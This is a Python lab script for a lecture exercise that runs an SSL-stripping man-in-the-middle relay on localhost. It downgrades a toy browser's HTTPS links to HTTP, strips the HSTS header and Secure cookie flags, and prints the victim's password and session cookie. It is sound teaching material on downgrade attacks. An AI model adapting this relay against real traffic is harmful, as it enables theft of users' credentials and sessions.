# strip_relay.py: stripping HTTPS. For Task 5 of Lecture 12.
#
#   python3 strip_relay.py      listens on 127.0.0.1:8082 (plain HTTP)
#
# The attacker runs a router on the path: every plain HTTP connection of Alice's browser comes to him
# (toy_browser.py --attacker sends them here). He talks to Alice in plain HTTP and to the shop in HTTPS:
#   - he never passes on the shop's redirect to https://, he fetches the HTTPS page himself;
#   - in every answer he changes https:// into http:// and removes the HSTS header and "Secure";
#   - he prints everything Alice sends: the password and the cookie (the login token the browser keeps).
# Only the standard library. Stop it with Ctrl+C.
#
# You do not need to read this file.

import http.client
import os
import ssl
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = 8082
SHOP_HTTPS_PORT = 8445
HERE = os.path.dirname(os.path.abspath(__file__))

# the attacker's own TLS connection to the shop (the shop is real: its certificate is fine)
context = ssl.create_default_context(cafile=os.path.join(HERE, "ca.pem"))
context.check_hostname = False


class Strip(BaseHTTPRequestHandler):
    def relay(self):
        print("[attacker] " + self.command + " http://shop.localhost" + self.path + " (plain HTTP from Alice)")
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        if len(body) > 0:
            print("[attacker] Alice sent: " + body.decode(errors="replace"))
        cookie = self.headers.get("Cookie")
        if cookie is not None:
            print("[attacker] Alice's cookie: " + cookie)
        headers = {"Host": "shop.localhost"}
        if cookie is not None:
            headers["Cookie"] = cookie
        if len(body) > 0:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        # the same request, but over HTTPS, to the real shop
        shop = http.client.HTTPSConnection("127.0.0.1", SHOP_HTTPS_PORT, context=context)
        shop.request(self.command, self.path, body=body, headers=headers)
        answer = shop.getresponse()
        page = answer.read()
        count = page.count(b"https://")
        page = page.replace(b"https://", b"http://")
        self.send_response(answer.status)
        for name, value in answer.getheaders():
            low = name.lower()
            if low == "strict-transport-security":
                print("[attacker] removed the header Strict-Transport-Security")
                continue
            if low in ("content-length", "server", "date", "connection"):
                continue
            if low == "location" and value.startswith("https://"):
                value = "http://" + value[8:]
                count = count + 1
            if low == "set-cookie":
                value = value.replace("; Secure", "")
            self.send_header(name, value)
        self.send_header("Content-Length", str(len(page)))
        self.end_headers()
        self.wfile.write(page)
        shop.close()
        if count > 0:
            print("[attacker] changed https:// into http:// (" + str(count) + " times)")

    def do_GET(self):
        self.relay()

    def do_POST(self):
        self.relay()

    def log_message(self, fmt, *args):
        pass


def main():
    try:
        server = ThreadingHTTPServer(("127.0.0.1", PORT), Strip)
    except OSError:
        print("port " + str(PORT) + " is busy: stop the server of the previous task (Ctrl+C), then try again")
        sys.exit(1)
    print("[attacker] waiting for Alice's plain HTTP on 127.0.0.1:" + str(PORT))
    try:
        server.serve_forever(poll_interval=0.5)
    except KeyboardInterrupt:
        print("[attacker] stopped")


main()
